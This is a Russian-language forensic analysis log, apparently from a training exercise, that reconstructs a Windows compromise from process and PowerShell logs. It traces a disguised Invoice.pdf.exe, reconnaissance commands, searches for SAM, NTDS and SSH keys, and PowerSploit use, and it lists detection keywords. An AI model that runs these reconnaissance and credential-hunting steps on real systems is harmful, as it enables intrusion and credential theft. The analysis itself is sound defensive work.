2024-02-02T18:05:04.000+0300,johndoe,,,6684,,C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe,"3,00",Редкий процесс,1,"""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe"" --type=u... [сокращено]"
2024-02-02T18:05:04.000+0300,SYSTEM,,,7160,,C:\Windows\System32\wbem\WmiApSrv.exe,"3,00",Редкий процесс,2,C:\Windows\system32\wbem\WmiApSrv.exe
2024-02-02T18:05:04.000+0300,johndoe,,,12216,,C:\Windows\System32\dllhost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\DllHost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}
2024-02-02T18:05:04.000+0300,johndoe,,,7620,,C:\Windows\System32\MoNotificationUx.exe,"3,00",Редкий процесс,1,%systemroot%\system32\MoNotificationUx.exe /NotificationType Reboot_Engaged /FormFactor Passive /Timeout 0
2024-02-02T18:05:04.000+0300,johndoe,,,8248,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=6168 -childID 17 -isForBrowser... [сокращено]"
2024-02-02T18:05:04.000+0300,johndoe,,,1280,,C:\Program Files\WindowsApps\MicrosoftWindows.Client.WebExperience_424.1301.40.0_arm64__cw5n1h2txyewy\Dashboard\WidgetService.exe,"3,00",Редкий процесс,1,"""C:\Program Files\WindowsApps\MicrosoftWindows.Client.WebExperience_424.1301.40.0_arm64__cw5n1h2txye... [сокращено]"
2024-02-02T18:05:04.000+0300,SYSTEM,,,6532,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s lfsvc
2024-02-02T18:05:04.000+0300,SYSTEM,,,2968,,C:\Windows\System32\SearchProtocolHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\System32\SearchProtocolHost.exe"" Global\UsGthrFltPipeMssGthrPipe3_ Global\UsGthrCtrlFltP... [сокращено]"
2024-02-02T18:05:04.000+0300,SYSTEM,,,11080,,C:\Windows\SysWOW64\SearchFilterHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SysWOW64\SearchFilterHost.exe"" 828 3140 3260 820 {85EE815A-7738-4808-A14A-3AD87E32A3BF}"
2024-02-02T18:05:04.000+0300,johndoe,,,11224,,C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe,"3,00",Редкий процесс,1,"""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe"" --type=u... [сокращено]"
2024-02-02T18:05:04.000+0300,johndoe,,,2760,,C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe,"3,00",Редкий процесс,1,"""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe"" --type=r... [сокращено]"
2024-02-02T18:05:04.000+0300,SYSTEM,,,1480,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p -s DsmSvc
2024-02-02T18:05:04.000+0300,johndoe,,,11788,,C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe,"3,00",Редкий процесс,1,"""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe"" --embedd... [сокращено]"
2024-02-02T18:05:04.000+0300,johndoe,,,6656,,C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe,"3,00",Редкий процесс,1,"""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe"" --type=c... [сокращено]"
2024-02-02T18:05:04.000+0300,johndoe,,,2280,,C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe,"3,00",Редкий процесс,1,"""C:\Program Files (x86)\Microsoft\EdgeWebView\Application\119.0.2151.58\msedgewebview2.exe"" --type=g... [сокращено]"
,,,,,,,,,,
2024-02-02T18:10:07.000+0300,SYSTEM,,,11452,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -s WPDBusEnum
2024-02-02T18:10:07.000+0300,SYSTEM,,,11080,,C:\Windows\SysWOW64\SearchFilterHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\SysWOW64\SearchFilterHost.exe"" 828 3140 3260 820 {85EE815A-7738-4808-A14A-3AD87E32A3BF}"
2024-02-02T18:10:07.000+0300,SYSTEM,,,2968,,C:\Windows\System32\SearchProtocolHost.exe,"3,00",Редкий процесс,2,"""C:\Windows\System32\SearchProtocolHost.exe"" Global\UsGthrFltPipeMssGthrPipe3_ Global\UsGthrCtrlFltP... [сокращено]"
2024-02-02T18:10:07.000+0300,johndoe,,,1864,,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,"3,00",Редкий процесс,2,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" ""C:\Users\johndoe\PowerSploit.psd1"""
2024-02-02T18:10:07.000+0300,johndoe,,,9048,,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,"3,00",Редкий процесс,1,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Not... [сокращено]"
,,,,,,,,,,
2024-02-02T18:15:09.000+0300,SYSTEM,,,11452,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k LocalSystemNetworkRestricted -s WPDBusEnum
2024-02-02T18:15:09.000+0300,johndoe,,,10472,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,2,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=9432 -childID 14 -isForBrowser... [сокращено]"
2024-02-02T18:15:09.000+0300,johndoe,,,3404,,C:\Program Files\Mozilla Firefox\firefox.exe,"3,00",Редкий процесс,1,"""C:\Program Files\Mozilla Firefox\firefox.exe"" -contentproc --channel=2816 -childID 18 -isForBrowser... [сокращено]"
2024-02-02T18:15:09.000+0300,johndoe,,,9380,,C:\Windows\System32\taskhostw.exe,"3,00",Редкий процесс,2,taskhostw.exe
,,,,,,,,,,
2024-02-02T18:20:11.000+0300,SYSTEM,,,2976,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p
,,,,,,,,,,
2024-02-02T18:25:14.000+0300,SYSTEM,,,2976,,C:\Windows\System32\svchost.exe,"3,00",Редкий процесс,2,C:\Windows\system32\svchost.exe -k netsvcs -p
2024-02-02T18:25:14.000+0300,johndoe,,,6696,,C:\Windows\System32\SearchProtocolHost.exe,"3,00",Редкий процесс,1,"""C:\Windows\System32\SearchProtocolHost.exe"" Global\UsGthrFltPipeMssGthrPipe_S-1-5-21-640337451-2358... [сокращено]"
2024-02-02T18:25:14.000+0300,johndoe,,,11716,,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,"3,00",Редкий процесс,2,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" ""C:\Users\johndoe\PowerSploit.psd1"""
2024-02-02T18:00:05.000+0300 - массовый запуск системных процессов и приложений пользователя

2024-02-02T18:05:04.000+0300 - работа системы продолжается, запускаются Edge WebView, службы обновлений

2024-02-02T18:10:07.000+0300 - !!!!! открывается файл PowerSploit.psd1 в Блокноте.

2024-02-02T18:15:09.000+0300 - Продолжает работать Firefox, системные службы

2024-02-02T18:20:11.000+0300 - Системные службы.

2024-02-02T18:25:14.000+0300 - PowerSpliot.psd1 открыт в Блокноте, запущен поиск...

PowerSploit активно используется для поиска уязвимостей, выполнения произвольного кода, кражи данных и закрепления в системе. Соотв., это уже важный нюанс.

Итак, сейчас я повторно просмотрел файл, теперь есть возможность составить таймлайн событий.

18:00:05 - Запускаются стандартные процессы пользователя (Firefox, Telegram, OneDrive). Система работает в штатном режиме.

18:05:04: "C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe". Юзер, вероятно, скачал и запустил вредоносный файл Invoice ( p.s., Invoice - cчет ). Он у нас в папке Downloads, у него двойное расширение ( для маскировки, нам же важно,что он exe).

Так, тут у нас начинается разветка...

18:10:07 - cmd.exe с очень длинной командой, использующей dir /s/b для массового поиска файлов на диске. Список искомых файлов включает конфигурации, логи, файлы учетных данных (.kdbx, id_rsa), дампы баз данных (SAM, SYSTEM, Ntds.dit), историю браузеров и многое другое.

Бамц, "C:\Users\johndoe\PowerSploit.psd1" через блокнот.

18:15:09 - 18:25:14 - Массовый поиск файлов продолжается, запускаются новые экземпляры cmd.exe и findstr.exe (PIDs 8492, 8496, 4896, 1440 ююю)

18:25:14 - Повторно запускается наш Invoice.pdf.exe (PID 11500 и 10796).

18:25:14: Снова открывается файл PowerSploit.psd1 в Блокноте (PID 11716).

18:25:14: Запускаются несколько экземпляров powershell.exe (PIDs 10500, 6212, 1888). Т.е. у нас тут выполнение скриптов, вероятно, из фреймворка PowerSploit.

Что нас пока выходит?

johndoe , вероятно, зашел на какой-то "левый" ресурс, скачал оттуда и запустил файл, замаскированный под документ пдф. Далее он у нас проводил разведку ( cmd.exe, findstr.exe, powershell.exe для поиска и сбора данных) , использовал PowerSploi ( для выполнения пост-эксплуатационных задач, привилегии там и пр. ). Что у нас по целям? Злоумышленник активно ищет пароли, ключи, конфигурационные файлы, дампы учетных записей и историю браузеров, пытается максимально закрепиться в системе.

Ну что, теперь переходим на win_events_process_audit.csv . Зачем? Определить родительский процесс для первого запуска Invoice.pdf.exe. Откуда он ыл запущен? Соотв,посмотреть, что было дальше... Также, надо бы посмотреть, какие процессы были порождены от Invoice.pdf.exe и powershell.exe.

В win_events_powershell_logs.csv надо бы найти логи, соответствующие времени запуска powershell.exe, это +- в 18:25:14. Проанализировать код выполняемых скриптов. Скорее всего, там будут команды PowerSploit. Собсна, узнаем подробнее,что искали, как искали.

Так, теперь по поводу network_extra_process_connections.csv - Invoice.pdf.exe, powershell.exe, их дочки,

Выявить IP-адрес C&C-сервера, с которым взаимодействовал злоумышленник. Там постараюсь выявить ip злоумышленника.

Так,что у нас по таблице (в целом, какие столбцы в файле).

_time — время.

user — кто.

cmdline — командная строка.

name — имя исполняемого файла.

parent_name — имя родительского процесса.

pid — PID процесса в виде hex. Тааак.

ppid — PID родительского процесса в hex.

path — полный путь к исполняемому файлу процесса.

parent_path — полный путь к родительскому процессу.

Что я сделаю? Для начала, обработаю файл win_events_process_audit.csv так, чтобы его легче было анализировать... Это как? Ну, как минимум, ppid и pid в десятичный вид, далее, добавлю столбец suspicious ( по каким параметрам буду смотреть? По наличию ключевых слов: 'Invoice.pdf.exe', 'PowerSploit', 'winPEAS', 'icacls', 'sc qc', 'findstr BINARY_PATH_NAME', 'reg save', 'reg restore'). Это не апогей, но простая пометка в отдельном столбце, что что-то из этого в данном логе присуствует - сделает анализ гораздо удобнее.

Так, разобрались, получили файл simplified_process_audit с ( как пример одной из строк:

time,user,name,parent_name,pid,ppid,path,parent_path,cmdline,suspicious
2024-02-02T18:16:05.000+0300,johndoe,cmd.exe,cmd.exe,1440,612,C:\Windows\System32\cmd.exe,C:\Windows\System32\cmd.exe,"C:\Windows\system32\cmd.exe /c sc qc ""XtaCache"" | findstr BINARY_PATH_NAME | findstr /i /v /l /c:""c:\windows\system32"" | findstr /v /c:""""""""",TRUE
)

Что делаем дальше? Объединяем, нам ведь нужно сопоставить информацию из предыдущего файла с информацией из нового, чтобы дополнить картину! Пишем скрипт, который объединяет два источника логов. Какие столбцы я туда добавлю? is_suspicious - процессы из предварительного анализа has_invoice - связь с вредоносным файлом Invoice.pdf.exe has_powersploit - использование хакерского фреймворка has_mass_search - массовый поиск файлов

Оке, сделали.Теперь начнем анализ.

Так, начнем с Invoice.pdf.exe в parent_name_audit :

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:26:42.000+0300,johndoe,cmd.exe,Invoice.pdf.exe,11696,11500,C:\Windows\System32\cmd.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,cmd.exe,FALSE,11696,2024-02-02T18:25:14.000+0300,johndoe,cmd.exe,,,11696.0,,C:\Windows\System32\cmd.exe,,455082d715fd23eac6e103ddb71528f3
2024-02-02T18:26:42.000+0300,johndoe,conhost.exe,Invoice.pdf.exe,3324,11500,C:\Windows\System32\conhost.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1,FALSE,3324,2024-02-02T18:25:14.000+0300,johndoe,\??\C:\Windows\system32\conhost.exe 0x4,,,3324.0,,C:\Windows\System32\conhost.exe,,46fc791fab87c092834a6e0626c2f079
2024-02-02T18:26:42.000+0300,johndoe,cmd.exe,Invoice.pdf.exe,5012,5420,C:\Windows\System32\cmd.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,cmd.exe,FALSE,5012,,,,,,,,,,
2024-02-02T18:26:42.000+0300,johndoe,conhost.exe,Invoice.pdf.exe,4600,5420,C:\Windows\System32\conhost.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1,FALSE,4600,,,,,,,,,,
2024-02-02T18:05:28.000+0300,johndoe,cmd.exe,Invoice.pdf.exe,920,10796,C:\Windows\System32\cmd.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,cmd.exe,FALSE,920,2024-02-02T18:25:14.000+0300,johndoe,cmd.exe,,,920.0,,C:\Windows\System32\cmd.exe,,455082d715fd23eac6e103ddb71528f3
2024-02-02T18:05:28.000+0300,johndoe,cmd.exe,Invoice.pdf.exe,920,10796,C:\Windows\System32\cmd.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,cmd.exe,FALSE,920,2024-02-02T18:05:04.000+0300,johndoe,cmd.exe,,,920.0,,C:\Windows\System32\cmd.exe,,455082d715fd23eac6e103ddb71528f3
2024-02-02T18:05:28.000+0300,johndoe,conhost.exe,Invoice.pdf.exe,10956,10796,C:\Windows\System32\conhost.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1,FALSE,10956,2024-02-02T18:25:14.000+0300,johndoe,\??\C:\Windows\system32\conhost.exe 0x4,,,10956.0,,C:\Windows\System32\conhost.exe,,46fc791fab87c092834a6e0626c2f079
2024-02-02T18:05:28.000+0300,johndoe,conhost.exe,Invoice.pdf.exe,10956,10796,C:\Windows\System32\conhost.exe,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1,FALSE,10956,2024-02-02T18:05:04.000+0300,johndoe,\??\C:\Windows\system32\conhost.exe 0x4,,,10956.0,,C:\Windows\System32\conhost.exe,,46fc791fab87c092834a6e0626c2f079
Так, с Invoice.pdf.exe в name_audit :

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:05:28.000+0300,JOHNDOE-V-W11$,Invoice.pdf.exe,explorer.exe,10796,5380,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,C:\Windows\explorer.exe,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" ",TRUE,10796,2024-02-02T18:25:14.000+0300,johndoe,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" ",,,10796.0,,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,,34fe8093bc4ddceadb639d5edf28651f
2024-02-02T18:05:28.000+0300,JOHNDOE-V-W11$,Invoice.pdf.exe,explorer.exe,10796,5380,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,C:\Windows\explorer.exe,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" ",TRUE,10796,2024-02-02T18:05:04.000+0300,johndoe,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" ",,,10796.0,,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,,34fe8093bc4ddceadb639d5edf28651f
2024-02-02T18:26:42.000+0300,JOHNDOE-V-W11$,Invoice.pdf.exe,explorer.exe,11500,5380,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,C:\Windows\explorer.exe,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" ",TRUE,11500,2024-02-02T18:25:14.000+0300,johndoe,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" ",,,11500.0,,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,,34fe8093bc4ddceadb639d5edf28651f
2024-02-02T18:26:42.000+0300,johndoe,Invoice.pdf.exe,explorer.exe,5420,5380,C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe,C:\Windows\explorer.exe,"""C:\Users\johndoe\Downloads\Invoice\Invoice\Invoice.pdf.exe"" ",TRUE,5420,,,,,,,,,,
Далее, cmd.exe в parent_name_audit:

Много

cmd.exe в name_audit:

Много

findstr.exe в name_audit:

....Короче, много....

А вот findstr.exe в findstr.exe:

пусто

Ну и, в добаввок, Telegram в name_audit:

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5

2024-02-02T18:00:11.000+0300,johndoe,Telegram.exe,explorer.exe,11548,5380,C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe,C:\Windows\explorer.exe,"""C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe"" ",FALSE,11548,,,,,,,,,,

2024-02-02T18:00:11.000+0300,johndoe,Telegram.exe,explorer.exe,8112,5380,C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe,C:\Windows\explorer.exe,"""C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe"" ",FALSE,8112,2024-02-02T18:00:05.000+0300,johndoe,"""C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe"" ",,,8112.0,,C:\Users\johndoe\AppData\Roaming\Telegram Desktop\Telegram.exe,,
OneDrive в name_audit:

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:00:11.000+0300,johndoe,OneDrive.exe,explorer.exe,8940,5380,C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe,C:\Windows\explorer.exe,"""C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe"" /background",FALSE,8940,2024-02-02T18:00:05.000+0300,johndoe,"""C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe"" /background",,,8940.0,,C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDrive.exe,,5ccac8c2f69120551589575965d0740b
2024-02-02T18:10:47.000+0300,JOHNDOE-V-W11$,OneDriveStandaloneUpdater.exe,svchost.exe,5256,1780,C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe,C:\Windows\System32\svchost.exe,"""C:\Users\johndoe\AppData\Local\Microsoft\OneDrive\OneDriveStandaloneUpdater.exe""",FALSE,5256,,,,,,,,,,
Notepad в name_audit:

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:10:47.000+0300,johndoe,Notepad.exe,Notepad.exe,9048,1864,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" /SESSION:Saem5ic0QkWlqM51BQdAEwEiQwA6AFwAVQBzAGUAcgBzAFwAawBhAHAAYQBsAGEAawBhAFwAUABvAHcAZ...",FALSE,9048,2024-02-02T18:10:07.000+0300,johndoe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" /SESSION:Saem5ic0QkWlqM51BQdAEwEiQwA6AFwAVQBzAGUAcgBzAFwAawBhAHAAYQBsAGEAawBhAFwAUABvAHcAZQByAFMAcABsAG8AaQB0AC4AcABzAGQAMQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBQAAAAHIDtwCAAAAAAAA",,,9048.0,,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,,70e686815f5797e97489cf4e94df7722
2024-02-02T18:10:47.000+0300,JOHNDOE-V-W11$,Notepad.exe,powershell.exe,1864,10500,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" ""C:\Users\johndoe\PowerSploit.psd1""",TRUE,1864,2024-02-02T18:10:07.000+0300,johndoe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" ""C:\Users\johndoe\PowerSploit.psd1""",,,1864.0,,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,,70e686815f5797e97489cf4e94df7722
2024-02-02T18:26:42.000+0300,JOHNDOE-V-W11$,Notepad.exe,powershell.exe,11716,1888,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" ""C:\Users\johndoe\PowerSploit.psd1""",TRUE,11716,2024-02-02T18:25:14.000+0300,johndoe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" ""C:\Users\johndoe\PowerSploit.psd1""",,,11716.0,,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,,70e686815f5797e97489cf4e94df7722
Notepad в parent:

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:10:47.000+0300,johndoe,Notepad.exe,Notepad.exe,9048,1864,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" /SESSION:Saem5ic0QkWlqM51BQdAEwEiQwA6AFwAVQBzAGUAcgBzAFwAawBhAHAAYQBsAGEAawBhAFwAUABvAHcAZ...",FALSE,9048,2024-02-02T18:10:07.000+0300,johndoe,"""C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe"" /SESSION:Saem5ic0QkWlqM51BQdAEwEiQwA6AFwAVQBzAGUAcgBzAFwAawBhAHAAYQBsAGEAawBhAFwAUABvAHcAZQByAFMAcABsAG8AaQB0AC4AcABzAGQAMQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBQAAAAHIDtwCAAAAAAAA",,,9048.0,,C:\Program Files\WindowsApps\Microsoft.WindowsNotepad_11.2312.18.0_arm64__8wekyb3d8bbwe\Notepad\Notepad.exe,,70e686815f5797e97489cf4e94df7722
whoami.exe в name_audit :

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:05:28.000+0300,johndoe,whoami.exe,cmd.exe,11444,920,C:\Windows\System32\whoami.exe,C:\Windows\System32\cmd.exe,whoami,FALSE,11444,,,,,,,,,,
net.exe в name_audit:

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:05:28.000+0300,johndoe,net.exe,cmd.exe,5140,920,C:\Windows\System32\net.exe,C:\Windows\System32\cmd.exe,net  localgroup administrators,FALSE,5140,,,,,,,,,,
Ну и net.exe в перент:

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:05:28.000+0300,johndoe,net1.exe,net.exe,640,5140,C:\Windows\System32\net1.exe,C:\Windows\System32\net.exe,C:\Windows\system32\net1  localgroup administrators,FALSE,640,,,,,,,,,,
tasklist:

time,user_audit,name_audit,parent_name_audit,pid_audit,ppid_audit,path_audit,parent_path_audit,cmdline_audit,suspicious,pid_str,_time,user_process,cmdline_process,name_process,parent_name_process,pid_process,ppid_process,path_process,parent_path_process,md5
2024-02-02T18:21:24.000+0300,johndoe,tasklist.exe,cmd.exe,10964,612,C:\Windows\System32\tasklist.exe,C:\Windows\System32\cmd.exe,tasklist  /SVC,FALSE,10964,,,,,,,,,,
explorer.exe (PID 5380) — корневой процесс. От него запущены несколько Invoice.pdf.exe (PID 10796, 11500, 5420), внутри которых — cmd.exe (920, 11696, 5012) с утилитами whoami, net запустил net1, tasklist, sc, icacls, findstr и соответствующие conhost.exe (3324, 10956, 4600). Параллельно explorer.exe запустил powershell.exe (10500, 6212, 1888) запустил Notepad.exe (1864, 11716) запустил PowerSploit.psd1.

В целом, получилось что-то такое ( схема неполная, но отражает суть ).

<img width="546" height="514" alt="image" src="https://github.com/user-attachments/assets/3a469744-07bf-4cf7-a978-286090b891b4" />


18:00:05 - Нормальная работа системы

18:05:04 - Первый запуск Invoice.pdf.exe

18:05:28 - Начало разведки (whoami, net, tasklist)

18:10:07 - Запуск PowerSploit и массовый поиск файлов ( Notepad.exe с PowerSploit.psd1 )

18:16:05 - Пик активности (sc, findstr, icacls)

18:25:14 - Повторный запуск вредоноса Invoice.pdf.exe и PowerSploit

18:26:42 - Финальная активность ( фин. запуск Invoice.pdf.exe )

Разведка системы - whoami, net, tasklist

Кража учетных данных - поиск SAM/SYSTEM, SSH-ключей

Анализ защиты - проверка служб и прав доступа

Пост-эксплуатация - выполнение PowerSploit скриптов

Теперь перейду к анализу файла win_events_powershell_logs.csv . Вцелом, он небольшой,так что справлюсь без автоматизаций, просто инструментами табличных редакторов.

PowerSploit

2024-02-02T18:06:04.000+0300,johndoe,,,,,,Import-Module C:\Users\johndoe\PowerSploit.psd1
